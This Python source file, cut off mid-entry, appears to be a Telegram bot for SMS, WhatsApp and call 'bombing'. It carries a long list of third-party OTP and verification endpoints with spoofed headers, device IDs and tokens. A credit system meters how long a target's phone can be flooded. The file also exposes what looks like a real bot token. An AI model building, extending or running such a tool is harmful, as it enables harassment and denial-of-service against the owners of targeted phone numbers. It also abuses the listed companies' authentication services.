"""
╔══════════════════════════════════════════════════════════════════╗
║                 MULTI BOMBER BOT — COMPLETE                      ║
║          Single-file version. Edit config section below.         ║
╚══════════════════════════════════════════════════════════════════╝
"""

# ══════════════════════════════════════════════════════════════
#  ★  CONFIGURATION  — edit here, nothing else needs changing  ★
# ══════════════════════════════════════════════════════════════

BOT_TOKEN        = "8775748561:AAHcwYsimrWTHhydRBlzFdhVx3z_Ld9o_rc"
OWNER_ID         = 7693340611
OWNER_USERNAME   = "@oyepprime"
DEVELOPER_LINK   = "https://t.me/oyepprime"
UPDATE_CHANNEL   = "https://t.me/oyepprime"
JOIN_CHANNEL     = "https://t.me/oyepprime"
DEFAULT_CREDITS  = 1
MINUTES_PER_CREDIT = 10

DEFAULT_FORCE_JOIN_CHANNELS = [
    {"username": "oyepprime",    "link": "https://t.me/oyepprime",    "label": "Force Join"},
]

DB_PATH = "bomber_bot.db"

# ══════════════════════════════════════════════════════════════
#  IMPORTS
# ══════════════════════════════════════════════════════════════

import asyncio
import json
import logging
import time
import urllib.parse
import aiosqlite
import aiohttp

from telegram import Update, BotCommand, BotCommandScopeChat, BotCommandScopeDefault, ChatMember
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes, ConversationHandler,
)
from telegram.constants import ParseMode
from telegram.error import TelegramError

# ══════════════════════════════════════════════════════════════
#  LOGGING
# ══════════════════════════════════════════════════════════════

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# ══════════════════════════════════════════════════════════════
#  PREMIUM EMOJI HTML
# ══════════════════════════════════════════════════════════════

ANNOUNCE  = '<tg-emoji emoji-id="5771695636411847302">📢</tg-emoji>'
PIN       = '<tg-emoji emoji-id="6129694470637100146">📌</tg-emoji>'
PARTY     = '<tg-emoji emoji-id="6208718471564368732">🎉</tg-emoji>'
CIRCLE    = '<tg-emoji emoji-id="5122933683820430249">⭕️</tg-emoji>'
ID_CARD   = '<tg-emoji emoji-id="6030656587830399914">🆔</tg-emoji>'
HOME_E    = '<tg-emoji emoji-id="5967822972931542886">🏠</tg-emoji>'
LINK      = '<tg-emoji emoji-id="4916086774649848789">🔗</tg-emoji>'
GEAR      = '<tg-emoji emoji-id="5258096772776991776">⚙</tg-emoji>'
CHART     = '<tg-emoji emoji-id="5431577498364158238">📊</tg-emoji>'
USERS     = '<tg-emoji emoji-id="5453957997418004470">👥</tg-emoji>'
ROCKET    = '<tg-emoji emoji-id="5895720492190404869">🚀</tg-emoji>'
GREEN_DOT = '<tg-emoji emoji-id="6240263082208140202">🟢</tg-emoji>'
WAVE      = '<tg-emoji emoji-id="5462910521739063094">👋</tg-emoji>'
SPARKLE   = '<tg-emoji emoji-id="5222108309795908493">✨</tg-emoji>'
PENCIL    = '<tg-emoji emoji-id="5172506385329422865">✍️</tg-emoji>'
GIFT      = '<tg-emoji emoji-id="5449800250032143374">🎁</tg-emoji>'
BLOCK     = '<tg-emoji emoji-id="5260293700088511294">⛔️</tg-emoji>'
LIGHTNING = '<tg-emoji emoji-id="6136326046171011765">⚡️</tg-emoji>'
CLOCK     = '<tg-emoji emoji-id="5850317551090800862">⏰</tg-emoji>'
PHONE_E   = '<tg-emoji emoji-id="5330483571763203568">💻</tg-emoji>'
LINE      = '<tg-emoji emoji-id="6307665627481903641">➖</tg-emoji>'

# ══════════════════════════════════════════════════════════════
#  BOMBING API LIST
# ══════════════════════════════════════════════════════════════

_UA  = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36"
_UA2 = "okhttp/4.9.0"

BOMB_APIS = [

    # ── Railway (primary) ─────────────────────────────────────
    {
        "name": "Railway-Bomber",
        "method": "GET",
        "url": lambda p: f"https://worker-production-e1f9.up.railway.app/start?phone={p}",
        "headers": {"User-Agent": _UA},
    },
    
    # ── Hungama OTP ────────────────────────────────────────────
    {
        "name": "Hungama",
        "method": "POST",
        "url": "https://communication.api.hungama.com/v1/communication/otp",
        "headers": {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "identifier": "home", "mlang": "en", "alang": "en",
            "country_code": "IN", "vlang": "en",
            "origin": "https://www.hungama.com",
            "referer": "https://www.hungama.com/",
            "accept-language": "en-IN,en-GB;q=0.9,en-US;q=0.8",
            "User-Agent": _UA,
        },
        "json": lambda p: {
            "mobileNo": p, "countryCode": "+91", "appCode": "un",
            "messageId": "1", "emailId": "", "subject": "Register",
            "priority": "1", "device": "web", "variant": "v1", "templateCode": 1,
        },
    },

    # ── MeruCab OTP ────────────────────────────────────────────
    {
        "name": "MeruCab",
        "method": "POST",
        "url": "https://merucabapp.com/api/otp/generate",
        "headers": {
            "Mid": "287187234baee1714faa43f25bdf851b3eff3fa9fbdc90d1d249bd03898e3fd9",
            "Oauthtoken": "", "AppVersion": "245", "ApiVersion": "6.2.55",
            "DeviceType": "Android", "DeviceId": "44098bdebb2dc047",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": _UA2,
        },
        "data": lambda p: f"mobile_number={p}",
    },
    
    # ── DaycoCindia OTP ────────────────────────────────────────
    {
        "name": "Dayco",
        "method": "POST",
        "url": "https://ekyc.daycoindia.com/api/nscript_functions.php",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": _UA,
            "Origin": "https://ekyc.daycoindia.com",
            "Referer": "https://ekyc.daycoindia.com/verify_otp.php",
        },
        "data": lambda p: f"api=send_otp&brand=dayco&mob={p}&resend_otp=resend_otp",
    },

    # ── Doubtnut OTP ───────────────────────────────────────────
    {
        "name": "Doubtnut",
        "method": "POST",
        "url": "https://api.doubtnut.com/v4/student/login",
        "headers": {
            "version_code": "1160", "has_upi": "false",
            "device_model": "ASUS_I005DA", "android_sdk_version": "28",
            "content-type": "application/json; charset=utf-8",
            "accept-encoding": "gzip", "user-agent": "okhttp/5.0.0-alpha.2",
        },
        "json": lambda p: {
            "app_version": "7.10.51",
            "aaid": "538bd3a8-09c3-47fa-9141-6203f4c89450",
            "course": "", "phone_number": p, "language": "en",
            "udid": "b751fb63c0ae17ba", "class": "",
            "gcm_reg_id": "eyZcYS-rT_i4aqYVzlSnBq:APA91bEsUXZ9BeWjN2cFFNP_Sy30-kNIvOUoEZgUWPgxI9svGS6MlrzZxwbp5FD6dFqUROZTqaaEoLm8aLe35Y-ZUfNtP4VluS7D76HFWQ0dglKpIQ3lKvw",
        },
    },

    # ── NoBroker OTP ───────────────────────────────────────────
    {
        "name": "NoBroker",
        "method": "POST",
        "url": "https://www.nobroker.in/api/v3/account/otp/send",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": _UA,
            "origin": "https://www.nobroker.in",
            "referer": "https://www.nobroker.in/",
            "accept-language": "en-IN,en-GB;q=0.9",
        },
        "data": lambda p: f"phone={p}&countryCode=IN",
    },

    # ── Shiprocket OTP ─────────────────────────────────────────
    {
        "name": "Shiprocket",
        "method": "POST",
        "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send",
        "headers": {
            "Accept": "application/json",
            "Content-Type": "application/json",
            "authorization": "Bearer null",
            "origin": "https://app.shiprocket.in",
            "referer": "https://app.shiprocket.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobileNumber": p},
    },

    # ── Tata Capital CALL ──────────────────────────────────────
    {
        "name": "TataCapital-Call",
        "method": "POST",
        "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
        "headers": {"Content-Type": "application/json"},
        "json": lambda p: {"phone": p, "applSource": "", "isOtpViaCallAtLogin": "true"},
    },

    # ── PenPencil OTP (sms) ────────────────────────────────────
    {
        "name": "PenPencil-SMS",
        "method": "POST",
        "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1",
        "headers": {
            "content-type": "application/json; charset=utf-8",
            "accept-encoding": "gzip", "user-agent": "okhttp/3.9.1",
        },
        "json": lambda p: {"organizationId": "5eb393ee95fab7468a79d189", "mobile": p},
    },

    # ── PenPencil OTP (whatsapp) ───────────────────────────────
    {
        "name": "PenPencil-WA",
        "method": "POST",
        "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=2",
        "headers": {
            "content-type": "application/json; charset=utf-8",
            "accept-encoding": "gzip", "user-agent": "okhttp/3.9.1",
        },
        "json": lambda p: {"organizationId": "5eb393ee95fab7468a79d189", "mobile": p},
    },

    # ── 1mg OTP (call) ─────────────────────────────────────────
    {
        "name": "1mg-Call",
        "method": "POST",
        "url": "https://www.1mg.com/auth_api/v6/create_token",
        "headers": {
            "content-type": "application/json; charset=utf-8",
            "accept-encoding": "gzip", "user-agent": "okhttp/3.9.1",
        },
        "json": lambda p: {"number": p, "is_corporate_user": False, "otp_on_call": True},
    },

    # ── Swiggy CALL ────────────────────────────────────────────
    {
        "name": "Swiggy-Call",
        "method": "POST",
        "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
        "headers": {
            "user-agent": "Swiggy-Android",
            "accept": "application/json; charset=utf-8",
            "content-type": "application/json; charset=utf-8",
            "accept-encoding": "gzip",
        },
        "json": lambda p: {"mobile": p},
    },

    # ── KPNFresh OTP (WEB) ─────────────────────────────────────
    {
        "name": "KPNFresh-Web",
        "method": "POST",
        "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB&version=1.0.0",
        "headers": {
            "x-app-id": "d7547338-c70e-4130-82e3-1af74eda6797",
            "x-channel-id": "WEB",
            "content-type": "application/json",
            "x-user-journey-id": "2fbdb12b-feb8-40f5-9fc7-7ce4660723ae",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone_number": {"number": p, "country_code": "+91"}},
    },

    # ── KPNFresh WA ────────────────────────────────────────────
    {
        "name": "KPNFresh-WA",
        "method": "POST",
        "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6",
        "headers": {
            "x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f",
            "x-app-version": "3.2.6",
            "x-user-journey-id": "faf3393a-018e-4fb9-8aed-8c9a90300b88",
            "content-type": "application/json; charset=UTF-8",
            "accept-encoding": "gzip", "user-agent": "okhttp/5.0.0-alpha.11",
        },
        "json": lambda p: {
            "notification_channel": "WHATSAPP",
            "phone_number": {"country_code": "+91", "number": p},
        },
    },

    # ── Servetel OTP ───────────────────────────────────────────
    {
        "name": "Servetel",
        "method": "POST",
        "url": "https://api.servetel.in/v1/auth/otp",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=utf-8",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 13; Infinix X671B Build/TP1A.220624.014)",
            "Connection": "Keep-Alive", "Accept-Encoding": "gzip",
        },
        "data": lambda p: f"mobile_number={p}",
    },

    # ── Lenskart OTP ───────────────────────────────────────────
    {
        "name": "Lenskart",
        "method": "POST",
        "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
        "headers": {
            "Content-Type": "application/json",
            "X-API-Client": "mobilesite",
            "X-Session-Token": "7836451c-4b02-4a00-bde1-15f7fb50312a",
            "X-Country-Code": "IN", "X-Country-Code-Override": "IN",
            "User-Agent": _UA,
            "Origin": "https://www.lenskart.com",
            "Referer": "https://www.lenskart.com/",
        },
        "data": lambda p: f'{{"captcha":null,"phoneCode":"+91","telephone":"{p}"}}',
    },

    # ── GoPinkCabs OTP ─────────────────────────────────────────
    {
        "name": "GoPinkCabs",
        "method": "POST",
        "url": "https://www.gopinkcabs.com/app/cab/customer/login_admin_code.php",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": _UA,
            "Referer": "https://www.gopinkcabs.com/app/cab/customer/step1.php",
        },
        "data": lambda p: f"check_mobile_number=1&contact={p}",
    },

    # ── Shemaroome OTP ─────────────────────────────────────────
    {
        "name": "Shemaroome",
        "method": "POST",
        "url": "https://www.shemaroome.com/users/resend_otp",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": _UA,
            "Referer": "https://www.shemaroome.com/users/sign_in",
        },
        "data": lambda p: f"mobile_no=%2B91{p}",
    },

    # ── Bikefixup OTP ──────────────────────────────────────────
    {
        "name": "Bikefixup",
        "method": "POST",
        "url": "https://api.bikefixup.com/api/v2/send-registration-otp",
        "headers": {
            "accept": "application/json",
            "accept-encoding": "gzip", "client": "app",
            "content-type": "application/json; charset=UTF-8",
            "user-agent": "Dart/3.6 (dart:io)",
        },
        "json": lambda p: {"phone": p, "app_signature": "4pFtQJwcz6y"},
    },

    # ── Rappi WA ───────────────────────────────────────────────
    {
        "name": "Rappi-WA",
        "method": "POST",
        "url": "https://services.rappi.com/api/rappi-authentication/login/whatsapp/create",
        "headers": {
            "Deviceid": "5df83c463f0ff8ff",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 7.1.2; SM-G965N Build/QP1A.190711.020)",
            "Accept": "application/json",
            "Content-Type": "application/json; charset=UTF-8",
            "Accept-Encoding": "gzip, deflate",
        },
        "json": lambda p: {"phone": p, "country_code": "+91"},
    },

    # ── Rappi (mxgrability) WA ─────────────────────────────────
    {
        "name": "Rappi-MX-WA",
        "method": "POST",
        "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create",
        "headers": {
            "Content-Type": "application/json; charset=utf-8",
            "Accept-Encoding": "gzip", "User-Agent": "okhttp/3.9.1",
        },
        "json": lambda p: {"country_code": "+91", "phone": p},
    },

    # ── Stratzy SMS ────────────────────────────────────────────
    {
        "name": "Stratzy-SMS",
        "method": "POST",
        "url": "https://stratzy.in/api/web/auth/sendPhoneOTP",
        "headers": {
            "content-type": "application/json",
            "User-Agent": _UA,
            "origin": "https://stratzy.in",
            "referer": "https://stratzy.in/login",
        },
        "json": lambda p: {"phoneNo": p},
    },

    # ── Stratzy WA ─────────────────────────────────────────────
    {
        "name": "Stratzy-WA",
        "method": "POST",
        "url": "https://stratzy.in/api/web/whatsapp/sendOTP",
        "headers": {
            "content-type": "application/json",
            "User-Agent": _UA,
            "origin": "https://stratzy.in",
            "referer": "https://stratzy.in/login",
        },
        "json": lambda p: {"phoneNo": p},
    },

    # ── WellAcademy OTP ────────────────────────────────────────
    {
        "name": "WellAcademy",
        "method": "POST",
        "url": "https://wellacademy.in/store/api/numberLoginV2",
        "headers": {
            "x-requested-with": "XMLHttpRequest",
            "accept": "application/json, text/javascript, */*; q=0.01",
            "content-type": "application/json; charset=UTF-8",
            "User-Agent": _UA,
            "origin": "https://wellacademy.in",
            "referer": "https://wellacademy.in/store/",
        },
        "json": lambda p: {"contact_no": p},
    },

    # ── BeepKart OTP ───────────────────────────────────────────
    {
        "name": "BeepKart",
        "method": "POST",
        "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp",
        "headers": {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "origin": "https://www.beepkart.com",
            "referer": "https://www.beepkart.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {
            "city": 362, "fullName": "", "phone": p, "source": "myaccount",
            "consent": False, "whatsappConsent": False,
        },
    },

    # ── LendingPlate OTP ───────────────────────────────────────
    {
        "name": "LendingPlate",
        "method": "POST",
        "url": "https://lendingplate.com/api.php",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "User-Agent": _UA,
            "Origin": "https://lendingplate.com",
            "Referer": "https://lendingplate.com/personal-loan",
        },
        "data": lambda p: f"mobiles={p}&resend=Resend&clickcount=3",
    },

    # ── Snitch OTP ─────────────────────────────────────────────
    {
        "name": "Snitch",
        "method": "POST",
        "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2",
        "headers": {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "client-id": "snitch_secret",
            "Origin": "https://www.snitch.com",
            "Referer": "https://www.snitch.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile_number": f"+91{p}"},
    },

    # ── GoKwik OTP ─────────────────────────────────────────────
    {
        "name": "GoKwik",
        "method": "POST",
        "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send",
        "headers": {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "gk-version": "20250421065835697",
            "gk-merchant-id": "19g6jlc658iad",
            "origin": "https://pdp.gokwik.co",
            "referer": "https://pdp.gokwik.co/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p, "country": "in"},
    },

    # ── Jockey SMS ─────────────────────────────────────────────
    {
        "name": "Jockey-SMS",
        "method": "GET",
        "url": lambda p: f"https://www.jockey.in/apps/jotp/api/login/send-otp/+91{p}?whatsapp=false",
        "headers": {
            "Host": "www.jockey.in",
            "Accept": "*/*", "User-Agent": _UA,
            "Referer": "https://www.jockey.in/",
        },
    },

    # ── Jockey WA ──────────────────────────────────────────────
    {
        "name": "Jockey-WA",
        "method": "GET",
        "url": lambda p: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{p}?whatsapp=true",
        "headers": {
            "Host": "www.jockey.in",
            "Accept": "*/*", "User-Agent": _UA,
            "Referer": "https://www.jockey.in/",
        },
    },

    # ── NewMe OTP ──────────────────────────────────────────────
    {
        "name": "NewMe",
        "method": "POST",
        "url": "https://prodapi.newme.asia/web/otp/request",
        "headers": {
            "User-Agent": _UA,
            "Content-Type": "application/json",
            "Origin": "https://newme.asia",
            "Referer": "https://newme.asia/",
        },
        "json": lambda p: {"mobile_number": p, "resend_otp_request": True},
    },

    # ── Univest OTP ────────────────────────────────────────────
    {
        "name": "Univest",
        "method": "GET",
        "url": lambda p: f"https://api.univest.in/api/auth/send-otp?type=web4&countryCode=91&contactNumber={p}",
        "headers": {
            "Host": "api.univest.in",
            "Accept-Encoding": "gzip", "User-Agent": "okhttp/3.9.1",
        },
    },

    # ── Foxy OTP ───────────────────────────────────────────────
    {
        "name": "Foxy",
        "method": "POST",
        "url": "https://www.foxy.in/api/v2/users/send_otp",
        "headers": {
            "Content-Type": "application/json",
            "Accept": "application/json", "Platform": "web",
            "X-Guest-Token": "01943c60-aea9-7ddc-b105-e05fbcf832be",
            "Origin": "https://www.foxy.in",
            "Referer": "https://www.foxy.in/onboarding",
            "User-Agent": _UA,
        },
        "json": lambda p: {
            "guest_token": "01943c60-aea9-7ddc-b105-e05fbcf832be",
            "user": {"phone_number": f"+91{p}"},
            "device": None, "invite_code": "",
        },
    },

    # ── Eka.care OTP ───────────────────────────────────────────
    {
        "name": "Eka-Care",
        "method": "POST",
        "url": "https://auth.eka.care/auth/init",
        "headers": {
            "Device-Id": "5df83c463f0ff8ff",
            "Flavour": "android", "Locale": "en",
            "Version": "1382", "Client-Id": "androidp",
            "Content-Type": "application/json; charset=UTF-8",
            "Accept-Encoding": "gzip",
            "User-Agent": "Dart/2.19 (dart:io)",
        },
        "json": lambda p: {"mobile": p, "via": "sms"},
    },

    # ═══════════════════════════════════════════════════════════
    #  NEW APIs ADDED FROM bbo.py AND nonstop bomberbot.py
    #  (All duplicate APIs removed, only new ones added)
    # ═══════════════════════════════════════════════════════════

    # ── PenPencil Register ─────────────────────────────────────
    {
        "name": "PenPencil-Register",
        "method": "POST",
        "url": "https://api.penpencil.co/v1/users/register/5eb393ee95fab7468a79d189?smsType=0",
        "headers": {
            "accept": "*/*",
            "content-type": "application/json",
            "origin": "https://www.pw.live",
            "referer": "https://www.pw.live/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile": p, "countryCode": "+91", "subOrgId": "SUB-PWLI000"},
    },

    # ── Zoho Store OTP ─────────────────────────────────────────
    {
        "name": "Zoho-Store",
        "method": "POST",
        "url": lambda p: f"https://store.zoho.com/api/v1/partner/affiliate/sendotp?mobilenumber=91{p}&countrycode=IN&country=india",
        "headers": {
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Connection": "keep-alive",
            "Content-Length": "0",
            "Origin": "https://www.zoho.com",
            "Referer": "https://www.zoho.com/",
            "User-Agent": _UA,
        },
    },

    # ── Aditya Birla OTP ───────────────────────────────────────
    {
        "name": "AdityaBirla",
        "method": "POST",
        "url": "https://udyogplus.adityabirlacapital.com/api/msme/Form/GenerateOTP",
        "headers": {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin": "https://udyogplus.adityabirlacapital.com",
            "Referer": "https://udyogplus.adityabirlacapital.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"MobileNumber={p}&functionality=signup",
    },

    # ── Muthoot Finance OTP ────────────────────────────────────
    {
        "name": "MuthootFinance",
        "method": "POST",
        "url": "https://www.muthootfinance.com/smsapi.php",
        "headers": {
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.muthootfinance.com",
            "referer": "https://www.muthootfinance.com/personal-loan",
            "User-Agent": _UA,
        },
        "data": lambda p: f"mobile={p}&pin=XjtYYEdhP0haXjo3",
    },

    # ── GoPaySense OTP ─────────────────────────────────────────
    {
        "name": "GoPaySense",
        "method": "POST",
        "url": "https://api.gopaysense.com/users/otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.gopaysense.com",
            "referer": "https://www.gopaysense.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p},
    },

    # ── IIFL Loans OTP ─────────────────────────────────────────
    {
        "name": "IIFL-Loans",
        "method": "POST",
        "url": "https://www.iifl.com/personal-loans?_wrapper_format=html&ajax_form=1&_wrapper_format=drupal_ajax",
        "headers": {
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            "origin": "https://www.iifl.com",
            "referer": "https://www.iifl.com/personal-loans",
            "User-Agent": _UA,
        },
        "data": lambda p: f"apply_for=18&full_name=Adnvs+Signh&mobile_number={p}&terms_and_condition=1",
    },

    # ── Open Capital OTP ───────────────────────────────────────
    {
        "name": "OpenCapital",
        "method": "POST",
        "url": "https://v2-api.bankopen.co/users/register/otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://app.opencapital.co.in",
            "referer": "https://app.opencapital.co.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"username": p, "is_open_capital": 1},
    },

    # ── Tata Capital Retail OTP ────────────────────────────────
    {
        "name": "TataCapital-Retail",
        "method": "POST",
        "url": "https://retailonline.tatacapital.com/web/api/shaft/nli-otp/shaft-generate-otp/partner",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.tatacapital.com",
            "referer": "https://www.tatacapital.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {
            "header": {
                "authToken": "MTI4OjoxMDAwMDo6ZDBmN2I4MGNiODIyNWY2MWMyNzMzN2I3YmM0MmY0NmQ6OjZlZTdjYTcwNDkyMmZlOTE5MGVlMTFlZDNlYzQ2ZDVhOjpkdmJuR2t5QW5qUmV2OHV5UDdnVnEyQXdtL21HcUlCMUx2NVVYeG5lb2M0PQ==",
                "identifier": "nli"
            },
            "body": {"mobileNumber": p}
        },
    },

    # ── TradeIndia OTP ─────────────────────────────────────────
    {
        "name": "TradeIndia",
        "method": "POST",
        "url": "https://apis.tradeindia.com/app_login_api/login_app",
        "headers": {
            "client_remote_address": "10.0.2.16",
            "content-type": "application/json",
            "accept-encoding": "gzip",
            "user-agent": "okhttp/4.11.0"
        },
        "json": lambda p: {"mobile": f"+91{p}"},
    },

    # ── Orange Health OTP ──────────────────────────────────────
    {
        "name": "OrangeHealth",
        "method": "POST",
        "url": "https://accounts.orangehealth.in/api/v1/user/otp/generate/",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.orangehealth.in",
            "referer": "https://www.orangehealth.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile_number": p, "customer_auto_fetch_message": True},
    },

    # ── JobHai OTP ─────────────────────────────────────────────
    {
        "name": "JobHai",
        "method": "POST",
        "url": "https://api.jobhai.com/auth/jobseeker/v3/send_otp",
        "headers": {
            "content-type": "application/json;charset=UTF-8",
            "device-id": "e97edd71-16a3-4835-8aab-c67cf5e21be1",
            "origin": "https://www.jobhai.com",
            "referer": "https://www.jobhai.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p},
    },

    # ── ISTeer Connect OTP ─────────────────────────────────────
    {
        "name": "ISTeer",
        "method": "POST",
        "url": "https://mconnect.isteer.co/mconnect/login",
        "headers": {
            "content-type": "application/json",
            "origin": "https://mvaahna.com",
            "referer": "https://mvaahna.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"mobile_number": f"+91{p}"},
    },

    # ── AstroSage Varta OTP ────────────────────────────────────
    {
        "name": "AstroSage-Varta",
        "method": "GET",
        "url": lambda p: f"https://varta.astrosage.com/sdk/registerAS?callback=myCallback&countrycode=91&phoneno={p}&deviceid=&jsonpcall=1&fromresend=0&operation_name=blank&_=1719472121119",
        "headers": {
            "referer": "https://www.astrosage.com/",
            "User-Agent": _UA,
        },
    },

    # ── Spinny OTP ─────────────────────────────────────────────
    {
        "name": "Spinny",
        "method": "POST",
        "url": "https://api.spinny.com/api/c/user/otp-request/v3/",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.spinny.com",
            "referer": "https://www.spinny.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"contact_number": p, "whatsapp": False, "code_len": 4},
    },

    # ── Dream11 Auth OTP ───────────────────────────────────────
    {
        "name": "Dream11",
        "method": "POST",
        "url": "https://www.dream11.com/auth/passwordless/init",
        "headers": {
            "content-type": "application/json",
            "device": "pwa",
            "origin": "https://www.dream11.com",
            "referer": "https://www.dream11.com/register",
            "User-Agent": _UA,
        },
        "json": lambda p: {"channel": "sms", "flow": "SIGNUP", "phoneNumber": p, "templateName": "default"},
    },

    # ── CityMall OTP ───────────────────────────────────────────
    {
        "name": "CityMall",
        "method": "POST",
        "url": "https://citymall.live/api/cl-user/auth/get-otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://citymall.live",
            "referer": "https://citymall.live/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone_number": p},
    },

    # ── Oyo Rooms OTP ──────────────────────────────────────────
    {
        "name": "OyoRooms",
        "method": "POST",
        "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en",
        "headers": {
            "content-type": "text/plain;charset=UTF-8",
            "origin": "https://www.oyorooms.com",
            "referer": "https://www.oyorooms.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p, "country_code": "+91", "nod": 4},
    },

    # ── MyMa Portal OTP ────────────────────────────────────────
    {
        "name": "MyMa-Portal",
        "method": "POST",
        "url": "https://portal.myma.in/custom-api/auth/generateotp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://app.myma.in",
            "referer": "https://app.myma.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"countrycode": "+91", "mobile": f"91{p}", "is_otpgenerated": False, "app_version": "-1"},
    },

    # ── Freedo Rentals OTP ─────────────────────────────────────
    {
        "name": "FreedoRentals",
        "method": "POST",
        "url": "https://api.freedo.rentals/customer/sendOtpForSignUp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://freedo.rentals",
            "referer": "https://freedo.rentals/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"email_id": "cokiwav528@avastu.com", "first_name": "Haiii", "mobile_number": p},
    },

    # ── Licious OTP ────────────────────────────────────────────
    {
        "name": "Licious",
        "method": "POST",
        "url": "https://www.licious.in/api/login/signup",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.licious.in",
            "referer": "https://www.licious.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"phone": p, "captcha_token": None},
    },

    # ── Bisleri OTP ────────────────────────────────────────────
    {
        "name": "Bisleri",
        "method": "POST",
        "url": "https://apis.bisleri.com/send-otp",
        "headers": {
            "content-type": "application/json",
            "origin": "https://www.bisleri.com",
            "referer": "https://www.bisleri.com/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"email": "abfhhfhcd@gmail.com", "mobile": p},
    },

    # ── EvitalRx OTP ───────────────────────────────────────────
    {
        "name": "EvitalRx",
        "method": "POST",
        "url": "https://www.evitalrx.in:4000/v3/login/signup_sendotp",
        "headers": {
            "Content-Type": "application/json",
            "Referer": "https://pharmacy.evitalrx.in/",
            "User-Agent": _UA,
        },
        "json": lambda p: {"pharmacy_name": "hfhfjfgfhkf", "mobile": p, "referral_code": "", "email_id": "jhvd@gmail.com", "zip_code": "110086"},
    },

    # ── QuickRide OTP ──────────────────────────────────────────
    {
        "name": "QuickRide",
        "method": "POST",
        "url": "https://pwa.getquickride.com/rideMgmt/probableuser/create/new",
        "headers": {
            "APP-TOKEN": "s16-q9fz-jy3p-rk",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": "https://pwa.getquickride.com",
            "Referer": "https://pwa.getquickride.com/",
            "User-Agent": _UA,
        },
        "data": lambda p: f"contactNo={p}&countryCode=%2B91&appName=Quick%20Ride",
    },

    # ── Clovia OTP ─────────────────────────────────────────────
    {
        "name": "Clovia",
        "method": "GET",
        "url": lambda p: f"https://www.clovia.com/api/v4/signup/check-existing-user/?phone={p}&isSignUp=true&email=&is_otp=True&token",
        "headers": {
            "referer": "https://www.clovia.com/",
            "User-Agent": _UA,
        },
    },

    # ── KwikFix OTP ────────────────────────────────────────────
    {
        "name": "KwikFix",
        "method": "POST",
        "url": "https://admin.kwikfixauto.in/api/auth/signupotp/",
        "headers": {
            "content-type": "application/json",
            "origin": "https://kwikfixauto.in",
            "referer": "https://kwikfixauto.in/",
            "User-Agent": _UA,
        },
